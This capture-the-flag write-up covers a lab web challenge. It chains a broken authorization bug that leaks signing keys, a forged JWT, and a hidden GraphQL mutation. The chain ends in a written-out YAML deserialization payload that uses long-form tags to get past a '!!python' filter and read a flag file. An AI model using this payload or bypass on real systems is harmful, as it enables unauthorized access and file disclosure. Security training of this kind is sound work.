# YamalBio / News Challenge Writeup

- Target: `http://192.168.1.128:5000`
- Stack fingerprint: FastAPI/Uvicorn, Strawberry-style GraphQL at `/graphql`.
- Flag: `CTF{y4ml_d3s3r1aliz4ti0n_m33ts_gr4phql_bfla}`

## Recon

The landing page exposes API usage in client JavaScript:

- `GET /api/bio` returns the public YAML bio.
- `POST /api/signup` and `POST /api/login` create/login users.
- `GET/PATCH /api/users/{user_id}` reads/updates a profile.
- `POST /graphql` has `submitBio` and hidden `commitBio` mutations.
- `GET /openapi.json` confirms the REST routes.

Common paths checked and not useful: `/robots.txt`, `/sitemap.xml`, `/docs`, `/redoc`, `/.env`, `/app.py`, `/main.py`, `/static/`.

## Exploit chain

1. Sign up and log in as a normal user. The JWT payload contains `user_id`, `name`, and `sign_key`.
2. Broken object-level authorization on `GET /api/users/{id}` allows reading other users. Users `1` and `2` have `can_edit_yaml_bio: true` and leak their `sign_key`.
3. Forge an HS256 JWT for `scout_1` using the leaked `sign_key`.
4. GraphQL introspection shows privileged mutations:

```graphql
mutation SubmitBio($payload: String!) {
  submitBio(payload: $payload) { id status message }
}

mutation {
  commitBio(submissionId: 6) { status message }
}
```

5. `commitBio` unsafely deserializes YAML. The filter blocks literal `!!python`, but the equivalent long-form tag bypasses it. The current instance allowlists `builtins.open` and `builtins.next`, which can be nested to read the first line of the flag file:

```yaml
flag2: !<tag:yaml.org,2002:python/object/apply:builtins.next> [!<tag:yaml.org,2002:python/object/apply:builtins.open> ["C:/Users/Jamal/Workspaces/dev/ctf-final/challenges/yaml/flag.txt"]]
```

The file content is serialized back into the public bio and is readable via `/api/bio`.

## Evidence

`GET /api/users/1` with a normal user's token returned:

```json
{"id":1,"name":"scout_1","can_edit_yaml_bio":true,"sign_key":"bf66627cf6a568c3ca6146efa37bf11b"}
```

Final `/api/bio` output included:

```yaml
flag2: CTF{y4ml_d3s3r1aliz4ti0n_m33ts_gr4phql_bfla}
```

[+] FLAG: `CTF{y4ml_d3s3r1aliz4ti0n_m33ts_gr4phql_bfla}`
